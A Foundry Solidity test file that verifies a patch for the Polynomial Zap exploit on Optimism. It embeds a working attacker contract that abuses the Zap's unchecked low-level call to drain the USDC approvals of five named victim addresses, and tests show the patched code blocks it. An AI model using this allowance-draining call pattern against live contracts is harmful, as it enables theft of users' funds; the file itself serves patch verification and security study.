// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Polynomial Zap exploit (Optimism, Nov-Dec 2022).
//
// The fix (patch/fix.diff): swapAndDeposit() requires `swapTarget` to be the 1inch
// AggregationRouterV4 before it makes its low-level call: a fixed one-entry version of
// the approved-target whitelist Polynomial shipped in its redeployed Zap. Both vulnerable
// deployments (0xDEEB... and 0xB162...) are patched, each from its own verified source
// (patch/src/<address>/PolynomialZap.sol). The patched runtimes in
// patch/runtime/<address>.hex are those sources compiled with the on-chain contracts'
// exact compiler settings; they are built by
// crypto-training's scripts/build-poc-patch.mjs and are the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-11-Polynomial_exp --match-path test/Polynomial_patch.sol -vv

interface IZap {
    function swapAndDeposit(
        address user,
        address token,
        address depositToken,
        address swapTarget,
        address vault,
        uint256 amount,
        bytes memory swapData
    ) external payable;
}

interface IToken {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

IToken constant USDC = IToken(0x7F5c764cBc14f9669B88837ca1490cCa17c31607);
IZap constant ZAP1 = IZap(0xDEEB242E045e5827Edf526399bd13E7fFEba4281);
IZap constant ZAP2 = IZap(0xB162f01C5BDA7a68292410aaA059E7Ce28D77c82);
address constant ETH_ADDRESS = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
address constant ONEINCH_ROUTER = 0x1111111254760F7ab3F16433eea9304126DCd199;

/// The DeFiHackLabs attack from test/Polynomial_exp.sol, moved into its own contract so
/// it can run against both versions. Same victims, same amounts, same calls.
contract PolynomialAttacker {
    address[] public victims = [
        0x6467024Ef6247A94c8cf60D50715aE71B8B1dfBf,
        0x59022C79236A0F90bAc80b29357bc1d3e6d227d5,
        0xDa1521c966bc95324E156f4F04B28F2804985da5,
        0xfd47c9Ad54D12Caa895FabCD4f7F4308a5F24161,
        0x316c42Af89b913429DBe4a86f30373172340A821
    ];

    function attack() external {
        for (uint256 i = 0; i < victims.length; i++) {
            address victim = victims[i];
            IZap zapContract = (victim == victims[0]) ? ZAP1 : ZAP2;
            zapContract.swapAndDeposit(
                victim, ETH_ADDRESS, address(this), address(USDC), address(this), 0, encodeTransferData(victim)
            );
        }
    }

    function encodeTransferData(address victim) internal view returns (bytes memory) {
        uint256 amount;
        if (victim == victims[0]) amount = USDC.balanceOf(victim);
        else if (victim == victims[1]) amount = 10 * 1e6;
        else amount = USDC.allowance(victim, address(ZAP2));
        return abi.encodeWithSelector(bytes4(0x23b872dd), victim, address(this), amount);
    }

    function victimCount() external view returns (uint256) {
        return victims.length;
    }

    // Stubs that neutralise the Zap's deposit tail (depositToken = vault = this).
    function balanceOf(address) public pure returns (uint256) {
        return 1;
    }

    function approve(address, uint256) public pure returns (bool) {
        return true;
    }

    function initiateDeposit(address, uint256) external {}
}

/// Minimal vault share token the stand-in router "swaps" into.
contract MockDepositToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// Stand-in for the 1inch router (its code is not in this PoC's fork state). Like a real
/// aggregator it pulls the input from its caller (the Zap) and pays the output back to it,
/// 1:1 into the deposit token. Storage-less, so its runtime can be etched at the router address.
contract MockRouter {
    function swap(address tokenIn, MockDepositToken tokenOut, uint256 amountIn) external payable {
        if (tokenIn == ETH_ADDRESS) require(msg.value == amountIn, "bad value");
        else require(IToken(tokenIn).transferFrom(msg.sender, address(this), amountIn), "pull failed");
        tokenOut.mint(msg.sender, amountIn);
    }
}

/// Stand-in Polynomial vault: pulls the deposit token from the Zap and credits `user`.
contract MockVault {
    MockDepositToken public immutable token;
    mapping(address => uint256) public deposits;

    constructor(MockDepositToken t) {
        token = t;
    }

    function initiateDeposit(address user, uint256 amount) external {
        token.transferFrom(msg.sender, address(this), amount);
        deposits[user] += amount;
    }
}

contract PolynomialPatchTest is Test {
    uint256 constant FORK_BLOCK = 39_343_642; // same block as test/Polynomial_exp.sol
    string constant PATCHED_RUNTIME_1 = "patch/runtime/0xdeeb242e045e5827edf526399bd13e7ffeba4281.hex";
    string constant PATCHED_RUNTIME_2 = "patch/runtime/0xb162f01c5bda7a68292410aaa059e7ce28d77c82.hex";
    uint256 constant STOLEN = 209_167_120; // 209.167120 USDC

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8550", FORK_BLOCK);
    }

    function _applyPatch() internal {
        vm.etch(address(ZAP1), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME_1))));
        vm.etch(address(ZAP2), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME_2))));
    }

    function _deployAttacker() internal returns (PolynomialAttacker) {
        return new PolynomialAttacker{salt: bytes32(uint256(0x9011))}();
    }

    function _victimBalances(PolynomialAttacker a) internal view returns (uint256[] memory bals, uint256 total) {
        uint256 n = a.victimCount();
        bals = new uint256[](n);
        for (uint256 i = 0; i < n; i++) {
            bals[i] = USDC.balanceOf(a.victims(i));
            total += bals[i];
        }
    }

    /// Control: on the original code the attack sweeps 209.167120 USDC from the five approvers.
    function test_vulnerable_drainsApprovedUsdc() public {
        PolynomialAttacker attacker = _deployAttacker();
        (, uint256 before) = _victimBalances(attacker);
        attacker.attack();
        (, uint256 afterTotal) = _victimBalances(attacker);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: victims lost", before - afterTotal, 6);
        assertEq(USDC.balanceOf(address(attacker)), STOLEN, "attacker sweeps the approvals");
        assertEq(before - afterTotal, STOLEN, "victims lose what the attacker gains");
    }

    /// The patched Zaps: the same attack reverts on its first call and no USDC moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        PolynomialAttacker attacker = _deployAttacker();
        (uint256[] memory before, uint256 totalBefore) = _victimBalances(attacker);
        uint256[] memory allowBefore = new uint256[](before.length);
        for (uint256 i = 0; i < before.length; i++) {
            allowBefore[i] = USDC.allowance(attacker.victims(i), i == 0 ? address(ZAP1) : address(ZAP2));
        }

        vm.expectRevert(bytes("INVALID_SWAP_TARGET"));
        attacker.attack();

        // Each victim attacked on its own (for each victim's full allowance) also fails:
        // the guard is not just the first call.
        for (uint256 i = 0; i < before.length; i++) {
            address victim = attacker.victims(i);
            IZap z = i == 0 ? ZAP1 : ZAP2;
            bytes memory data = abi.encodeWithSelector(bytes4(0x23b872dd), victim, address(attacker), allowBefore[i]);
            vm.expectRevert(bytes("INVALID_SWAP_TARGET"));
            z.swapAndDeposit(victim, ETH_ADDRESS, address(attacker), address(USDC), address(attacker), 0, data);
        }

        (uint256[] memory afterBals, uint256 totalAfter) = _victimBalances(attacker);
        for (uint256 i = 0; i < before.length; i++) {
            assertEq(afterBals[i], before[i], "victim balance unchanged");
            assertEq(
                USDC.allowance(attacker.victims(i), i == 0 ? address(ZAP1) : address(ZAP2)),
                allowBefore[i],
                "victim allowance unchanged"
            );
        }
        emit log_named_decimal_uint("patched: victims' USDC before", totalBefore, 6);
        emit log_named_decimal_uint("patched: victims' USDC after", totalAfter, 6);
        emit log_named_decimal_uint("patched: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker gets nothing");
    }

    /// The patched Zap still does its job: a USDC holder zaps through the router and the
    /// vault credits exactly the swapped amount to that user.
    function test_patched_usdcZapThroughRouterDeposits() public {
        _applyPatch();
        vm.etch(ONEINCH_ROUTER, address(new MockRouter()).code);
        MockDepositToken share = new MockDepositToken();
        MockVault vault = new MockVault(share);

        address user = 0xDa1521c966bc95324E156f4F04B28F2804985da5; // holds USDC and approved 0xB162
        uint256 amount = 50e6;
        assertGe(USDC.allowance(user, address(ZAP2)), amount);
        uint256 userBefore = USDC.balanceOf(user);

        bytes memory swapData = abi.encodeCall(MockRouter.swap, (address(USDC), share, amount));
        vm.prank(user);
        ZAP2.swapAndDeposit(user, address(USDC), address(share), ONEINCH_ROUTER, address(vault), amount, swapData);

        assertEq(USDC.balanceOf(user), userBefore - amount, "user paid the amount it zapped");
        assertEq(USDC.balanceOf(ONEINCH_ROUTER), amount, "router received the input");
        assertEq(vault.deposits(user), amount, "vault credited the user");
        assertEq(USDC.balanceOf(address(ZAP2)), 0, "zap keeps nothing");
        emit log_named_decimal_uint("patched: deposited for user via router", vault.deposits(user), 6);
    }

    /// The ETH branch of the other patched deployment also still works through the router.
    function test_patched_ethZapThroughRouterDeposits() public {
        _applyPatch();
        vm.etch(ONEINCH_ROUTER, address(new MockRouter()).code);
        MockDepositToken share = new MockDepositToken();
        MockVault vault = new MockVault(share);

        address user = makeAddr("user");
        vm.deal(user, 1 ether);
        bytes memory swapData = abi.encodeCall(MockRouter.swap, (ETH_ADDRESS, share, 1 ether));
        vm.prank(user);
        ZAP1.swapAndDeposit{value: 1 ether}(
            user, ETH_ADDRESS, address(share), ONEINCH_ROUTER, address(vault), 1 ether, swapData
        );

        assertEq(vault.deposits(user), 1 ether, "vault credited the user");
        assertEq(ONEINCH_ROUTER.balance, 1 ether, "router received the ETH");
        assertEq(address(ZAP1).balance, 0, "zap keeps nothing");
    }
}
